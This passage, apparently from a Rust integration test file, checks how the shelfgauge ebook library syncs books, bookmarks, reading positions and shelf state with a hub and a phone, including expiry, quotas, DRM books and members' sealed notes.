    use shelfgauge::hub_client::{HubClient, HubUrl, sync};

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    let mark = lib
        .json(
            &format!("/book/{book}/annotations"),
            serde_json::json!({ "block": "b4" }),
        )
        .await;
    let mark: serde_json::Value = serde_json::from_str(&mark.body).unwrap();
    let mark = mark["id"].as_str().unwrap().to_owned();
    assert_eq!(lib.outbox(), 1);

    let account = lib.account().unwrap();
    let userdata = std::sync::Arc::clone(&lib.userdata);
    let url = HubUrl::parse(&hub.url).unwrap();
    let pushed = tokio::task::spawn_blocking({
        let account = account.clone();
        let library = lib.hub_library();
        move || {
            let target = sync::Target::of(&library, &account).unwrap();
            sync::push(&userdata, target, &account, &HubClient::new(url))
        }
    })
    .await
    .unwrap()
    .unwrap();
    assert_eq!((pushed.sent, pushed.refused), (1, 0));
    assert_eq!(lib.outbox(), 0);
    let phone = lib.phone(&hub).await;
    let records = phone.pull(&hub).await;
    assert!(
        records
            .iter()
            .any(|(k, id, d)| k == "annotation" && *id == mark && d.is_some())
    );
}

/// V3 Phase 53.7: the Bookshelf lists the person's own shelf, each book once.
#[tokio::test]
async fn the_bookshelf_lists_the_books_on_the_shelf() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let link = format!("href=\"/book/{book}\"");
    assert!(!lib.get("/bookshelf").await.body.contains("On the shelf"));
    assert_eq!(lib.publish(book).await, "published");
    let page = lib.get("/bookshelf").await.body;
    assert!(
        page.contains("On the shelf") && page.contains(&link),
        "{page}"
    );
    assert!(!page.contains("shelf-note"), "on the hub: no note");
    // The list folds (V3 Phase 56.5): open, its number for the folded line.
    assert!(
        page.contains(r#"data-fold="shelf" open>"#)
            && page.contains(r#"<h2>On the shelf</h2> <span class="fold-count">1</span>"#),
        "{page}"
    );

    let set = |sql: &str| lib.userdata.lock().execute_batch(sql).unwrap();
    for (state, note) in [
        ("uploading", "Not on the hub yet"),
        ("expired", "No longer on the hub"),
    ] {
        set(&format!("UPDATE hub_shelf SET state = '{state}'"));
        let page = lib.get("/bookshelf").await.body;
        assert!(page.contains(note), "{state}: {page}");
    }
    set("UPDATE hub_shelf SET state = 'removing'");
    assert!(!lib.get("/bookshelf").await.body.contains("On the shelf"));
    set("UPDATE hub_shelf SET state = 'published'");

    // Being read: under Currently reading only, and back on the shelf once finished.
    lib.json(
        &format!("/book/{book}/position"),
        serde_json::json!({ "block": "b3" }),
    )
    .await;
    let page = lib.get("/bookshelf").await.body;
    assert!(page.contains("Currently reading"), "{page}");
    assert!(!page.contains("On the shelf"), "{page}");
    lib.post(&format!("/book/{book}/finished"), &[("finished", "1")])
        .await;
    let page = lib.get("/bookshelf").await.body;
    assert!(!page.contains("Currently reading"), "{page}");
    assert!(
        page.contains("On the shelf") && page.contains(&link),
        "{page}"
    );

    // Another person's shelf is never shown.
    set(
        "PRAGMA foreign_keys = OFF; UPDATE hub_shelf SET profile_id = 99; \
         PRAGMA foreign_keys = ON;",
    );
    assert!(!lib.get("/bookshelf").await.body.contains("On the shelf"));
}

/// A book read only at the computer is not on the phone's Bookshelf: Currently reading
/// says so and offers to send it.
#[tokio::test]
async fn currently_reading_says_what_is_not_on_the_phone() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    lib.json(
        &format!("/book/{book}/position"),
        serde_json::json!({ "block": "b3" }),
    )
    .await;
    let only = "Only on this computer";
    let send = format!("action=\"/book/{book}/hub\" data-upload-progress");
    let page = lib.get("/bookshelf").await.body;
    assert!(page.contains(only) && page.contains(&send), "{page}");

    assert_eq!(lib.publish(book).await, "published");
    let page = lib.get("/bookshelf").await.body;
    assert!(page.contains("Currently reading"), "{page}");
    assert!(
        !page.contains("phone-note") && !page.contains(&send),
        "{page}"
    );

    let set = |sql: &str| lib.userdata.lock().execute_batch(sql).unwrap();
    for (sql, note, sendable) in [
        ("state = 'uploading'", "Not on the hub yet", true),
        ("state = 'expired'", "No longer on the hub", true),
        ("state = 'removing'", "Being taken off your shelf", false),
        (
            "state = 'published', kind = 'file'",
            "As a book file",
            false,
        ),
    ] {
        set(&format!("UPDATE hub_shelf SET {sql}"));
        let page = lib.get("/bookshelf").await.body;
        assert!(page.contains(note), "{sql}: {page}");
        assert_eq!(page.contains(&send), sendable, "{sql}");
    }

    // A reader sees the note alone: only admins send books.
    set("DELETE FROM hub_shelf; UPDATE profiles SET role = 'reader'");
    let page = lib.get("/bookshelf").await.body;
    assert!(page.contains(only) && !page.contains(&send), "{page}");

    // Without an account on the hub there is no phone to speak of.
    set("UPDATE hub_accounts SET gone_at = 1");
    assert!(!lib.get("/bookshelf").await.body.contains("phone-note"));
}

#[tokio::test]
async fn removing_from_the_shelf_deletes_the_copy_and_the_records() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    lib.json(
        &format!("/book/{book}/annotations"),
        serde_json::json!({ "block": "b2" }),
    )
    .await;
    assert_eq!(lib.publish(book).await, "published");
    let id = lib.shelf()[0].publication.unwrap().to_string();
    let token = lib.phone(&hub).await.token;

    assert_eq!(lib.shelf_action(book, "remove").await, "removed");
    assert!(lib.shelf().is_empty());
    assert_eq!(lib.outbox(), 0);
    let (status, _) = hub.blob(token.as_str(), &id, "manifest").await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    let records = hub.records(token.as_str()).await;
    let mut kinds: Vec<&str> = records.iter().map(|(k, _, _)| k.as_str()).collect();
    kinds.sort();
    assert_eq!(
        kinds,
        ["delivery", "p", "shelf_release"],
        "the delivery, the annotation and a release, if a device wrote one"
    );
    assert!(
        records.iter().all(|(_, _, data)| data.is_none()),
        "all deleted"
    );

    // The bookmark stays in this library; the book can go on the shelf again.
    let card = lib.get(&format!("/book/{book}?hub=removed")).await;
    assert!(card.body.contains("Bookmarks (1)"), "{}", card.body);
    assert!(card.body.contains("Read on phone"));
    assert!(card.body.contains("The book is deleted on the hub"));
}

#[tokio::test]
async fn removing_while_the_hub_is_down_waits_for_the_next_sync() {
    use shelfgauge::hub_client::store::ShelfState;

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    hub.stop().await;

    assert_eq!(lib.shelf_action(book, "remove").await, "removing");
    let shelf = lib.shelf();
    assert_eq!(shelf[0].state, ShelfState::Removing);
    assert_eq!(lib.outbox(), 1, "the shelf item's deletion waits");
    let card = lib.get(&format!("/book/{book}?hub=removing")).await;
    assert!(card.body.contains("Being taken off your shelf"));
    assert!(card.body.contains("could not be reached"));
    assert_eq!(lib.publish(book).await, "unreachable");
}

#[tokio::test]
async fn expired_publications_can_be_published_again() {
    use shelfgauge::hub_client::store::ShelfState;

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    let old = lib.shelf()[0].clone();
    let token = lib.hub_library().token.as_str().to_owned();
    // As the hub's expiry does.
    let id = old.publication.unwrap().to_string();
    let (status, _) = hub
        .api(
            Method::DELETE,
            &format!("pub/{id}"),
            Some(token.as_str()),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT);

    lib.sync().await;
    assert_eq!(lib.shelf()[0].state, ShelfState::Expired);
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(card.body.contains("Publish again"), "{}", card.body);

    assert_eq!(lib.publish(book).await, "published");
    let new = lib.shelf()[0].clone();
    assert_eq!(new.state, ShelfState::Published);
    assert_ne!(new.publication, old.publication);
    assert_ne!(new.book_key, old.book_key, "a book key is never reused");
    let (_, list) = hub
        .api(Method::GET, "pub", Some(token.as_str()), None)
        .await;
    assert_eq!(list["publications"].as_array().unwrap().len(), 1);
}

#[tokio::test]
async fn drm_books_never_go_on_the_shelf() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("locked.epub");
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(
        card.body.contains("never leave this library"),
        "{}",
        card.body
    );
    assert!(!card.body.contains("Read on phone"));
    assert_eq!(lib.publish(book).await, "protected");
    assert!(lib.shelf().is_empty());
    let token = lib.phone(&hub).await.token;
    let (_, list) = hub
        .api(Method::GET, "pub", Some(token.as_str()), None)
        .await;
    assert!(list["publications"].as_array().unwrap().is_empty());
}

#[tokio::test]
async fn a_refused_upload_leaves_nothing_behind() {
    let hub = TestHub::start_with(|config| config.quotas.max_bytes = 1000).await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "quota");
    assert!(lib.shelf().is_empty());
    let token = lib.phone(&hub).await.token;
    let (_, list) = hub
        .api(Method::GET, "pub", Some(token.as_str()), None)
        .await;
    assert!(list["publications"].as_array().unwrap().is_empty());
    let card = lib.get(&format!("/book/{book}?hub=quota")).await;
    assert!(card.body.contains("quota is used up"));
}

#[tokio::test]
async fn without_a_hub_account_the_card_has_no_shelf() {
    let lib = Lib::new("", "Home");
    let book = lib.book("book.txt");
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(!card.body.contains("On your phone"));
    let reply = lib
        .post(&format!("/book/{book}/hub"), &[("action", "publish")])
        .await;
    assert_eq!(reply.status, StatusCode::BAD_REQUEST);
}

/// Regression: a book removed from the library (a rescan with its drive unmounted)
/// must not delete its marks on the devices, even when changes were still queued.
#[tokio::test]
async fn a_book_removed_from_the_library_keeps_its_records_on_the_hub() {
    use shelfgauge::hub_client::{HubClient, HubUrl, sync};

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let mark = lib
        .json(
            &format!("/book/{book}/annotations"),
            serde_json::json!({ "block": "b2" }),
        )
        .await;
    let mark: serde_json::Value = serde_json::from_str(&mark.body).unwrap();
    let mark = mark["id"].as_str().unwrap().to_owned();
    lib.json(
        &format!("/book/{book}/position"),
        serde_json::json!({ "block": "b3" }),
    )
    .await;
    assert_eq!(lib.publish(book).await, "published");

    // Changes queued, not pushed yet.
    let note = lib
        .json(
            &format!("/annotation/{mark}/note"),
            serde_json::json!({ "note": "queued" }),
        )
        .await;
    assert_eq!(note.status, StatusCode::OK, "{}", note.body);
    lib.json(
        &format!("/book/{book}/position"),
        serde_json::json!({ "block": "b4" }),
    )
    .await;
    assert_eq!(lib.outbox(), 2);
    {
        let conn = lib.userdata.lock();
        conn.execute(
            "UPDATE annotations SET deleted_at = 1, deleted_reason = 'book_removed'",
            [],
        )
        .unwrap();
        conn.execute(
            "UPDATE reading_positions SET deleted_at = 1, deleted_reason = 'book_removed'",
            [],
        )
        .unwrap();
    }

    let account = lib.account().unwrap();
    let phone = lib.phone(&hub).await;
    let push = |account: shelfgauge::hub_client::store::HubAccount| {
        let userdata = std::sync::Arc::clone(&lib.userdata);
        let url = HubUrl::parse(&hub.url).unwrap();
        let library = lib.hub_library();
        tokio::task::spawn_blocking(move || {
            let target = sync::Target::of(&library, &account).unwrap();
            sync::push(&userdata, target, &account, &HubClient::new(url)).unwrap()
        })
    };
    assert_eq!(
        push(account.clone()).await.unwrap().sent,
        0,
        "nothing to push"
    );
    assert_eq!(lib.outbox(), 0);
    let records = hub.records(&phone.token).await;
    assert_eq!(records.len(), 3);
    assert!(
        records.iter().all(|(_, _, data)| data.is_some()),
        "{records:?}"
    );

    // Taking the book off the shelf deletes them all, also those of the removed book.
    assert_eq!(lib.shelf_action(book, "remove").await, "removed");
    let records = hub.records(&phone.token).await;
    assert!(
        records.iter().all(|(_, _, data)| data.is_none()),
        "{records:?}"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_double_click_on_open_on_phone_uploads_once() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let (a, b) = tokio::join!(lib.publish(book), lib.publish(book));
    let mut codes = [a, b];
    codes.sort();
    assert!(
        codes == ["busy", "published"] || codes == ["published", "published"],
        "{codes:?}"
    );
    let token = lib.phone(&hub).await.token;
    let (_, list) = hub
        .api(Method::GET, "pub", Some(token.as_str()), None)
        .await;
    assert_eq!(list["publications"].as_array().unwrap().len(), 1);
    // Publishing a published book again keeps its copy.
    let before = lib.shelf()[0].publication;
    assert_eq!(lib.publish(book).await, "published");
    assert_eq!(lib.shelf()[0].publication, before);
}

/// A library on the hub with a bookmark on a published book and the owner's phone,
/// which has pulled everything.
async fn with_phone() -> (TestHub, Lib, common::hub::Phone, i64, String) {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let mark = lib.bookmark(book, "b2").await;
    assert_eq!(lib.publish(book).await, "published");
    let phone = lib.phone(&hub).await;
    (hub, lib, phone, book, mark)
}

/// The note and deletion time of annotation `id` in the library.
fn note(lib: &Lib, id: &str) -> (Option<String>, Option<i64>) {
    lib.userdata
        .lock()
        .query_row(
            &format!("SELECT note, deleted_at FROM annotations WHERE id = '{id}'"),
            [],
            |r| Ok((r.get(0)?, r.get(1)?)),
        )
        .unwrap()
}

#[tokio::test]
async fn the_library_and_the_owners_phone_share_the_marks() {
    let (hub, lib, phone, book, mark) = with_phone().await;
    let records = phone.pull(&hub).await;
    assert!(records.iter().any(|(k, _, _)| k == "delivery"));
    // The phone adds a bookmark and moves the position.
    let mut added = phone.record(&hub, "annotation", &mark).await;
    let new_id = "1b4e28ba-2fa1-11d2-883f-0016d3cca427";
    added["id"] = serde_json::json!(new_id);
    added["start_block"] = serde_json::json!(4);
    added["end_block"] = serde_json::json!(4);
    let t = shelfgauge::annotations::now();
    added["created_at"] = serde_json::json!(t);
    added["updated_at"] = serde_json::json!(t);
    phone.push(&hub, "annotation", new_id, Some(added)).await;
    let content = lib.shelf()[0].content_key.clone();
    let position_id = keys::content_id(&content);
    let position = serde_json::json!({
        "content_key": URL_SAFE_NO_PAD.encode(&content), "block": 5, "offset": 0,
        "suffix": "", "progress": 100, "book_title": "T", "book_authors": "A",
        "updated_at": t,
    });
    phone
        .push(&hub, "position", &position_id, Some(position))
        .await;

    lib.sync().await;
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(card.body.contains("Bookmarks (2)"), "{}", card.body);
    assert!(card.body.contains("read?at=b5"), "{}", card.body);
    assert_eq!(lib.outbox(), 0, "a merge is not pushed back");
    let exported = std::fs::read_dir(lib.library.annotations_dir())
        .map(|d| d.count())
        .unwrap_or(0);
    assert!(exported > 0, "the export follows the merge");
}

#[tokio::test]
async fn a_newer_edit_beats_a_deletion_and_a_newer_deletion_beats_an_edit() {
    let (hub, lib, phone, _book, mark) = with_phone().await;
    let t = shelfgauge::annotations::now();

    // The phone deletes at t, the library edits the note at t + 10: the edit wins.
    let mut deleted = phone.record(&hub, "annotation", &mark).await;
    deleted["deleted_at"] = serde_json::json!(t);
    deleted["updated_at"] = serde_json::json!(t);
    phone
        .push(&hub, "annotation", &mark, Some(deleted.clone()))
        .await;
    lib.sql(&format!(
        "UPDATE annotations SET note = 'kept', updated_at = {} WHERE id = '{mark}'",
        t + 10
    ));
    lib.sync().await;
    assert_eq!(note(&lib, &mark), (Some("kept".into()), None));
    let on_hub = phone.record(&hub, "annotation", &mark).await;
    assert_eq!(on_hub["note"], "kept");
    assert_eq!(on_hub["deleted_at"], serde_json::Value::Null);

    // Now the deletion is newer: it wins.
    lib.sql(&format!(
        "UPDATE annotations SET note = 'lost', updated_at = {} WHERE id = '{mark}'",
        t + 20
    ));
    lib.sync().await;
    let mut deleted = phone.record(&hub, "annotation", &mark).await;
    deleted["deleted_at"] = serde_json::json!(t + 30);
    deleted["updated_at"] = serde_json::json!(t + 30);
    phone.push(&hub, "annotation", &mark, Some(deleted)).await;
    lib.sync().await;
    assert_eq!(note(&lib, &mark).1, Some(t + 30));
    let reason: String = lib.value(&format!(
        "SELECT deleted_reason FROM annotations WHERE id = '{mark}'"
    ));
    assert_eq!(reason, "user");
    assert_eq!(lib.outbox(), 0);
}

#[tokio::test]
async fn edits_at_the_same_second_end_the_same_everywhere() {
    let (hub, lib, phone, _book, mark) = with_phone().await;
    let t = shelfgauge::annotations::now() + 5;
    lib.sql(&format!(
        "UPDATE annotations SET note = 'from home', updated_at = {t} WHERE id = '{mark}'"
    ));
    lib.sync().await;
    // The phone saved its edit in the same second, after the library's reached the hub.
    let mut edited = phone.record(&hub, "annotation", &mark).await;
    assert_eq!(edited["note"], "from home");
    edited["note"] = serde_json::json!("from the phone");
    phone.push(&hub, "annotation", &mark, Some(edited)).await;
    lib.sync().await;
    // The bytewise larger plaintext wins: "from the phone" > "from home".
    assert_eq!(note(&lib, &mark).0.as_deref(), Some("from the phone"));
    assert_eq!(
        phone.record(&hub, "annotation", &mark).await["note"],
        "from the phone",
        "the library did not push its losing edit over it"
    );
}

#[tokio::test]
async fn a_shelf_item_deleted_on_the_phone_takes_the_book_off_the_shelf() {
    let (hub, lib, phone, book, mark) = with_phone().await;
    let reply = lib
        .json(
            &format!("/book/{book}/position"),
            serde_json::json!({ "block": "b3" }),
        )
        .await;
    assert_eq!(reply.status, StatusCode::NO_CONTENT, "{}", reply.body);
    lib.sync().await;
    let entry = lib.shelf()[0].clone();
    let publication = entry.publication.unwrap().to_string();
    let position_id = keys::content_id(&entry.content_key);
    assert!(phone.record(&hub, "position", &position_id).await["block"] == 3);

    // The book is taken off the Bookshelf on the phone.
    phone.release(&hub, &entry.content_key).await;
    lib.sync().await;
    // The library completes the removal in the same round.
    assert!(lib.shelf().is_empty());
    assert_eq!(lib.outbox(), 0);
    let (status, _) = hub.blob(&phone.token, &publication, "manifest").await;
    assert_eq!(status, StatusCode::NOT_FOUND, "the publication is deleted");
    let records = phone.pull(&hub).await;
    let live: Vec<_> = records
        .iter()
        .filter(|(kind, _, plain)| kind != "library_key" && plain.is_some())
        .collect();
    assert!(live.is_empty(), "marks and position deleted: {live:?}");
    // Kept in the library.
    let kept: i64 = lib.value(&format!(
        "SELECT count(*) FROM annotations WHERE id = '{mark}' AND deleted_at IS NULL"
    ));
    assert_eq!(kept, 1, "local marks stay");
    let position: i64 =
        lib.value("SELECT count(*) FROM reading_positions WHERE deleted_at IS NULL AND block = 3");
    assert_eq!(position, 1, "the position stays");
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(card.body.contains("Read on phone"), "{}", card.body);

    // Published again, the book comes back with its marks and position.
    assert_eq!(lib.publish(book).await, "published");
    lib.sync().await;
    assert_eq!(
        phone.record(&hub, "annotation", &mark).await["id"],
        mark.as_str()
    );
    assert_eq!(
        phone.record(&hub, "position", &position_id).await["block"],
        3
    );
}

#[tokio::test]
async fn a_newer_shelf_entry_beats_a_members_removal() {
    use shelfgauge::hub_client::store::ShelfState;

    let (hub, lib, phone, _book, _mark) = with_phone().await;
    let entry = lib.shelf()[0].clone();
    phone.release(&hub, &entry.content_key).await;
    // The library changed its entry after the phone's deletion reached the hub.
    let later = shelfgauge::annotations::now() + 3600;
    lib.sql(&format!("UPDATE hub_shelf SET updated_at = {later}"));
    lib.sync().await;
    let shelf = lib.shelf();
    assert_eq!(shelf.len(), 1);
    assert_eq!(shelf[0].state, ShelfState::Published);
    let manifest = hub
        .blob(
            &phone.token,
            &entry.publication.unwrap().to_string(),
            "manifest",
        )
        .await;
    assert_eq!(manifest.0, StatusCode::OK, "the publication stays");
}

#[tokio::test]
async fn a_book_file_removed_on_the_phone_leaves_the_shelf() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let mark = lib.bookmark(book, "b2").await;
    lib.export(book).await;
    let phone = lib.phone(&hub).await;
    lib.sync().await;
    let entry = lib.shelf()[0].clone();
    assert_eq!(entry.kind, shelfgauge::hub_client::store::ShelfKind::File);
    // The owner's own shelf entry, a personal record.
    let id = keys::content_id(&entry.content_key);
    assert!(phone.record(&hub, "shelf_item", &id).await["kind"] == "file");
    phone.push(&hub, "shelf_item", &id, None).await;
    lib.sync().await;
    assert!(lib.shelf().is_empty());
    let records = phone.pull(&hub).await;
    assert!(
        records
            .iter()
            .filter(|(kind, _, _)| kind == "annotation" || kind == "delivery")
            .all(|(_, _, plain)| plain.is_none()),
        "{records:?}"
    );
    assert!(note(&lib, &mark).1.is_none(), "the bookmark stays");
}

#[tokio::test]
async fn the_finished_mark_travels_between_the_phone_and_the_library() {
    let (hub, lib, phone, book, _mark) = with_phone().await;
    let content = lib.shelf()[0].content_key.clone();
    let position_id = keys::content_id(&content);
    let t = shelfgauge::annotations::now();
    // The phone marks the book finished.
    let position = |at: i64, finished: Option<serde_json::Value>| {
        let mut p = serde_json::json!({
            "content_key": URL_SAFE_NO_PAD.encode(&content), "block": 5, "offset": 0,
            "suffix": "", "progress": 420, "book_title": "T", "book_authors": "A",
            "updated_at": at,
        });
        if let Some(finished) = finished {
            p["finished_at"] = finished;
        }
        p
    };
    phone
        .push(
            &hub,
            "position",
            &position_id,
            Some(position(t, Some(t.into()))),
        )
        .await;
    lib.sync().await;
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(card.body.contains("aria-pressed=\"true\""), "{}", card.body);
    assert!(card.body.contains("read 42 %"), "the progress stays");
    assert!(
        !lib.get("/bookshelf")
            .await
            .body
            .contains("Currently reading")
    );

    // A 0.22 reader's record without the field keeps the mark.
    phone
        .push(&hub, "position", &position_id, Some(position(t + 1, None)))
        .await;
    lib.sync().await;
    let finished: Option<i64> =
        lib.value("SELECT finished_at FROM reading_positions WHERE deleted_at IS NULL");
    assert_eq!(finished, Some(t));

    // Unmarked in the library: the phone gets `null`.
    let reply = lib
        .post(
            &format!("/book/{book}/finished"),
            &[("finished", "0"), ("back", "book")],
        )
        .await;
    assert_eq!(reply.status, StatusCode::SEE_OTHER);
    lib.sync().await;
    let record = phone.record(&hub, "position", &position_id).await;
    assert_eq!(record["finished_at"], serde_json::Value::Null);
    assert_eq!(record["progress"], 420);
    assert!(
        lib.get("/bookshelf")
            .await
            .body
            .contains("Currently reading")
    );
}

#[tokio::test]
async fn records_of_a_book_this_library_lacks_are_kept_for_later() {
    let hub = TestHub::start().await;
    let lib = Lib::with_books(&hub.url, "Laptop", &[]);
    lib.create_library(&hub.invite()).await;
    let phone = lib.phone(&hub).await;
    // The phone has a book from elsewhere on the shelf, with a mark.
    let content = vec![9u8; 16];
    let item = serde_json::json!({
        "publication": null, "book_key": null,
        "content_key": URL_SAFE_NO_PAD.encode(&content), "kind": "file",
        "instance": "Elsewhere", "title": "Far book", "authors": "A",
        "updated_at": 1_800_000_000, "format_version": 2,
    });
    phone
        .push(&hub, "shelf_item", &keys::content_id(&content), Some(item))
        .await;
    let mark = "0f8fad5b-d9cb-469f-a165-70867728950e";
    let annotation = serde_json::json!({
        "id": mark, "content_key": URL_SAFE_NO_PAD.encode(&content),
        "start_block": 2, "start_offset": 0, "end_block": 2, "end_offset": 0, "text": "",
        "prefix": "", "suffix": "s", "section_title": null, "note": null,
        "book_title": "Far book", "book_authors": "A", "created_at": 1, "updated_at": 5,
        "deleted_at": null,
    });
    phone.push(&hub, "annotation", mark, Some(annotation)).await;
    lib.sync().await;
    assert_eq!(
        lib.shelf().len(),
        1,
        "the shelf lists the book from Elsewhere"
    );
    // On the Bookshelf without a link: there is no page for it here.
    let page = lib.get("/bookshelf").await.body;
    assert!(
        page.contains("On the shelf") && page.contains("Far book"),
        "{page}"
    );
    assert!(page.contains("As a book file"), "{page}");
    assert!(!page.contains("href=\"/book/"), "{page}");
    let orphan: i64 = lib.value(&format!(
        "SELECT book_id FROM annotations WHERE id = '{mark}' AND deleted_at IS NULL"
    ));
    assert_eq!(orphan, 0, "no book here yet");
    assert_eq!(lib.outbox(), 0);

    // A scan's cleanup keeps them while the book is on the shelf, even with no
    // retention (regression: they were marked removed and purged).
    let exporter = shelfgauge::annotations::export::Exporter::new(
        lib.library.annotations_dir(),
        "http://127.0.0.1:8742/",
    );
    shelfgauge::annotations::attach::cleanup_library(&lib.library, &lib.userdata, &exporter, 0)
        .unwrap();
    let kept: i64 = lib.value(&format!(
        "SELECT count(*) FROM annotations WHERE id = '{mark}' AND deleted_at IS NULL"
    ));
    assert_eq!(kept, 1);
}

#[tokio::test]
async fn marks_at_places_the_book_does_not_have_do_not_break_its_pages() {
    // A buggy device could push them; the hub cannot forge them (AEAD).
    let (hub, lib, phone, book, mark) = with_phone().await;
    let t = shelfgauge::annotations::now() + 5;
    let base = phone.record(&hub, "annotation", &mark).await;
    for (id, start, start_offset, end_offset) in [
        ("far-away-0000", 99_999, 0, 4),
        ("backwards-0000", 2, 10, 3),
    ] {
        let mut odd = base.clone();
        odd["id"] = serde_json::json!(id);
        odd["start_block"] = serde_json::json!(start);
        odd["end_block"] = serde_json::json!(start);
        odd["start_offset"] = serde_json::json!(start_offset);
        odd["end_offset"] = serde_json::json!(end_offset);
        odd["created_at"] = serde_json::json!(t);
        odd["updated_at"] = serde_json::json!(t);
        phone.push(&hub, "annotation", id, Some(odd)).await;
    }
    lib.sync().await;
    let merged: i64 = lib
        .value("SELECT count(*) FROM annotations WHERE id IN ('far-away-0000', 'backwards-0000')");
    assert_eq!(merged, 2);
    for uri in [
        format!("/book/{book}"),
        format!("/book/{book}/annotations"),
        format!("/book/{book}/read"),
        format!("/book/{book}/read?part=2"),
    ] {
        let reply = lib.get(&uri).await;
        assert_eq!(reply.status, StatusCode::OK, "{uri}: {}", reply.body);
    }
}

/// V3 Phase 42: a member's marks are sealed under their personal key; the library
/// never opens them, keeps their bytes as they lie on the hub in its sealed backup,
/// and its own marks of the member's profile stay on this computer.
#[tokio::test]
async fn a_members_note_never_reaches_the_library_but_its_backup_does() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let owner_mark = lib.bookmark(book, "b2").await;
    assert_eq!(lib.publish(book).await, "published");
    let (anna, secret, one_time) = lib.invite_someone(&hub, "Anna").await;
    let member = hub.redeem(&secret, &one_time, "anna").await;
    // Anna's device bookmarks the book in her account, under her personal key.
    let owner_phone = lib.phone(&hub).await;
    let mut mark = owner_phone.record(&hub, "annotation", &owner_mark).await;
    let anna_mark = "2c1e28ba-2fa1-11d2-883f-0016d3cca427";
    mark["id"] = serde_json::json!(anna_mark);
    mark["note"] = serde_json::json!("Anna's own thought");
    common::hub::push_personal(
        &hub,
        &member.token,
        &member.personal,
        "annotation",
        anna_mark,
        Some(mark),
    )
    .await;
    lib.sync().await;
    let count = |sql: &str| -> i64 { lib.value(sql) };
    assert_eq!(
        count(&format!(
            "SELECT count(*) FROM annotations WHERE id = '{anna_mark}'"
        )),
        0,
        "never opened by the library"
    );
    assert_eq!(
        count(&format!(
            "SELECT count(*) FROM annotations WHERE profile_id = {anna}"
        )),
        0
    );
    // The backup holds exactly the bytes on the hub.
    let on_hub: Vec<_> = (hub.records(&member.token).await.into_iter())
        .filter(|(kind, _, _)| kind == "p")
        .collect();
    assert_eq!(on_hub.len(), 1);
    let account: shelfgauge::hub::AccountId = member.account.parse().unwrap();
    let kept = shelfgauge::hub_client::backup::records(&lib.userdata.lock(), &account).unwrap();
    assert_eq!(kept, [(on_hub[0].1.clone(), on_hub[0].2.clone().unwrap())]);
    assert!(lib.root().join(".shelfgauge/backup.sqlite").exists());
    // A mark the admin makes in Anna's profile here stays here.
    lib.sql(&format!(
        "INSERT INTO annotations (id, profile_id, book_key, book_id, start_block,
             start_offset, end_block, end_offset, text, prefix, suffix, book_title,
             book_authors, created_at, updated_at)
         SELECT 'local-mark', {anna}, book_key, book_id, 1, 0, 1, 0, '', '', '', 'T', 'A', 1, 1
           FROM annotations WHERE id = '{owner_mark}'"
    ));
    assert_eq!(lib.outbox(), 0);
    lib.sync().await;
    let anna_records = hub.records(&member.token).await;
    assert_eq!(anna_records.len(), on_hub.len() + 1, "and the library key");
    // The owner's phone sees only the owner's records.
    assert!(!(owner_phone.pull(&hub).await.iter()).any(|(_, id, _)| id == anna_mark));
}

#[tokio::test]
async fn a_sync_notices_expired_publications_and_reports_errors() {
    use shelfgauge::hub_client::store::ShelfState;

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    // The hub drops the copy (as after `publication_expiry_days`).
    let token = lib.hub_library().token.as_str().to_owned();
    let id = lib.shelf()[0].publication.unwrap().to_string();
    hub.api(
        Method::DELETE,
        &format!("pub/{id}"),
        Some(token.as_str()),
        None,
    )
    .await;
    lib.sync().await;
    assert_eq!(lib.shelf()[0].state, ShelfState::Expired);
    let account = lib.account().unwrap();
    assert!(account.synced_at.is_some());
    assert!(account.last_seq > 0);

    hub.stop().await;
    let reply = lib.post("/profile/devices", &[("action", "sync")]).await;
    assert_eq!(reply.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(reply.body.contains("cannot be reached"));
    let account = lib.account().unwrap();
    assert!(account.sync_error.unwrap().contains("cannot be reached"));
}

#[tokio::test]
async fn the_worker_syncs_at_start() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    assert!(lib.account().unwrap().synced_at.is_none());

    let worker = shelfgauge::web::hub_sync::start(lib.state.clone());
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    while lib.account().unwrap().synced_at.is_none() {
        assert!(
            std::time::Instant::now() < deadline,
            "the worker did not sync"
        );
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    worker.abort();
}

#[tokio::test]
async fn the_hub_reading_view_has_what_reader_js_needs() {
    // templates/hub/read.html repeats read.html's markup for reader.js, which runs on
    // both unchanged: every element it looks for must be in both pages.
